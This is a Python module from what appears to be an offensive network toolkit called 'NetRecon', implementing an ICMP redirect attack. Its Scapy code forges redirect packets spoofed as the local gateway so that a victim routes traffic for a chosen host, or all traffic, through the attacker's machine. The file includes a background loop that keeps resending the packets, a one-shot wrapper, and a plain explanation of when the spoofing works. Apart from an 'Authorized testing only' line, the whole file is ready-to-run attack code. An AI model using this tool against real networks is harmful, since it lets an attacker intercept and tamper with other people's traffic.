"""
NetRecon — ICMP Redirect Attack
Sends ICMP Type 5 Code 1 (Redirect for Host) packets to manipulate
a victim's routing table, redirecting traffic for a target host
through the attacker machine — an alternative to ARP poisoning.

How it works (simple explanation)
-----------------------------------
Normally when you send data to google.com, your computer asks your
router which path to use.  An ICMP Redirect packet is a message that
*looks* like it came from your router, telling your computer:
  "Hey, to reach [target], send packets to ME instead."
Your computer then starts routing that traffic through the attacker.

⚠  Only works if:
  • The victim has ICMP Redirect processing enabled (most Linux
    systems disable it by default; Windows/macOS accept it).
  • Attacker is on the same subnet as the victim.
  • IP forwarding is enabled on attacker machine.

⚠  Authorized testing only.
"""

from __future__ import annotations

import atexit
import signal
import threading
import time
from typing import Optional


class ICMPRedirect:
    """ICMP Type 5 Code 1 redirect attacker.

    Sends spoofed ICMP redirects that tell ``victim_ip`` to route
    traffic destined for ``target_host`` through ``attacker_ip``
    (the local machine) instead of the gateway.

    Usage::

        r = ICMPRedirect(
            victim_ip   = "192.168.1.5",
            gateway_ip  = "192.168.1.1",
            target_host = "8.8.8.8",
            interface   = "eth0",
        )
        r.start()            # runs in background
        time.sleep(30)
        r.stop()

    Args:
        victim_ip:   IP of the host whose routing we manipulate.
        gateway_ip:  The real gateway IP (used as spoofed sender).
        target_host: The specific destination host to redirect
                     (e.g. ``"8.8.8.8"`` redirects Google DNS traffic).
                     Pass ``"0.0.0.0/0"`` to redirect all traffic (Code 0).
        interface:   Network interface to send from.
        attacker_ip: Override the redirect new-gateway IP.
                     Defaults to ``get_local_ip(interface)``.
        interval:    Seconds between redirect bursts (default 5).
        count:       Packets per burst (default 3).
    """

    def __init__(
        self,
        victim_ip:   str,
        gateway_ip:  str,
        target_host: str,
        interface:   str = "eth0",
        attacker_ip: Optional[str] = None,
        interval:    float = 5.0,
        count:       int   = 3,
    ):
        self.victim_ip   = victim_ip
        self.gateway_ip  = gateway_ip
        self.target_host = target_host
        self.interface   = interface
        self.attacker_ip = attacker_ip or self._get_local_ip(interface)
        self.interval    = interval
        self.count       = count

        self._running = False
        self._thread: Optional[threading.Thread] = None
        self._packets_sent = 0

        atexit.register(self.stop)
        for sig in (signal.SIGINT, signal.SIGTERM):
            try:
                signal.signal(sig, self._signal_handler)
            except (OSError, ValueError):
                pass

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Begin sending ICMP redirects in a background thread."""
        self._running = True
        self._thread = threading.Thread(
            target=self._loop, daemon=True, name="icmp-redirect"
        )
        self._thread.start()

    def stop(self) -> None:
        """Stop sending redirects."""
        self._running = False
        if self._thread and self._thread.is_alive():
            self._thread.join(timeout=5)

    def is_running(self) -> bool:
        return self._running

    @property
    def packets_sent(self) -> int:
        return self._packets_sent

    # ── Single-shot methods ───────────────────────────────────────────────────

    def send_redirect(self) -> int:
        """Send one burst of ICMP redirect packets.

        Returns:
            Number of packets sent this call.
        """
        sent = self._craft_and_send()
        self._packets_sent += sent
        return sent

    # ── Internal ──────────────────────────────────────────────────────────────

    def _loop(self) -> None:
        while self._running:
            try:
                self.send_redirect()
            except Exception:
                pass
            time.sleep(self.interval)

    def _craft_and_send(self) -> int:
        """Craft and send ICMP Type 5 Code 1 redirect packets via Scapy."""
        from scapy.all import (
            IP, ICMP, UDP, send,
            RandShort,
        )

        # Inner packet: fake UDP fragment that "triggered" the redirect
        # Must look like it came from the gateway to the victim
        inner = (
            IP(src=self.victim_ip, dst=self.target_host)
            / UDP(sport=RandShort(), dport=80)
        )

        # Outer ICMP redirect: spoofed to look like it's from the gateway
        pkt = (
            IP(src=self.gateway_ip, dst=self.victim_ip)
            / ICMP(
                type=5,       # Redirect
                code=1,       # Redirect for Host
                gw=self.attacker_ip,  # "Use this new gateway"
            )
            / inner
        )

        send(pkt, count=self.count, verbose=False, iface=self.interface)
        return self.count

    @staticmethod
    def _get_local_ip(interface: str) -> str:
        """Get the local IP address for the given interface."""
        try:
            import subprocess
            r = subprocess.run(
                ["ip", "-4", "addr", "show", interface],
                capture_output=True, text=True, timeout=3,
            )
            for line in r.stdout.splitlines():
                line = line.strip()
                if line.startswith("inet "):
                    return line.split()[1].split("/")[0]
        except Exception:
            pass
        return "127.0.0.1"

    def _signal_handler(self, signum, frame) -> None:
        self.stop()
        raise SystemExit(0)


# ─────────────────────────────────────────────────────────────────────────────
# Convenience wrapper
# ─────────────────────────────────────────────────────────────────────────────

def send_icmp_redirect(
    victim_ip:   str,
    gateway_ip:  str,
    target_host: str,
    interface:   str = "eth0",
    count:       int = 5,
) -> int:
    """One-shot: send ``count`` ICMP redirects without starting a thread.

    Args:
        victim_ip:   Target host to manipulate.
        gateway_ip:  Real gateway (spoofed as sender).
        target_host: Destination to redirect.
        interface:   Outgoing interface.
        count:       Number of packets to send.

    Returns:
        Number of packets sent.
    """
    r = ICMPRedirect(victim_ip, gateway_ip, target_host, interface, count=count)
    return r.send_redirect()
